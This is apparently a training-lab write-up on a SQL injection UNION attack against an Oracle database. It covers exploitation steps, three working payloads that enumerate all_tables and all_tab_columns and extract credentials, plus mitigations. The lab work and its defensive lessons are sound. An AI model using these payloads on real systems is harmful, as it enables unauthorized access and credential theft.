# SQL Injection - Listing Database Contents on Oracle

## Vulnerability Name

SQL injection UNION attack to list Oracle database contents.

## Description

The category filter was vulnerable to SQL injection. The backend database was Oracle, so metadata enumeration used Oracle system views instead of `information_schema`. By discovering the users table and its randomized credential columns, the administrator password was extracted and used to complete the lab.

## Exploitation Steps

1. Captured the category filter request in Burp Proxy and sent it to Repeater.
2. Confirmed the column count using Oracle-compatible `UNION SELECT ... FROM dual` probes.
3. Queried `all_tables` to identify the users table.
4. Queried `all_tab_columns` and then extracted usernames and passwords.
5. Logged in as `administrator` and confirmed the lab banner changed to `Solved`.

## Payloads Used

List tables:

```text
' UNION SELECT table_name, NULL FROM all_tables--
```

List columns:

```text
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_WWBHGZ'--
```

Extract credentials:

```text
' UNION SELECT USERNAME_FHQCHT, PASSWORD_XDIMSY FROM USERS_WWBHGZ--
```

Observed lab-specific identifiers:

```text
Table: USERS_WWBHGZ
Username column: USERNAME_FHQCHT
Password column: PASSWORD_XDIMSY
```

## Mitigation Techniques

1. Use parameterized SQL queries.
2. Do not concatenate user-controlled input into SQL statements.
3. Restrict database user privileges on system metadata views.
4. Store passwords using strong salted hashes.
5. Monitor for suspicious metadata queries against `all_tables` and `all_tab_columns`.

## Key Learnings

Database-specific metadata matters. Oracle enumeration uses `all_tables` and `all_tab_columns`, while non-Oracle databases commonly expose similar information through `information_schema`.
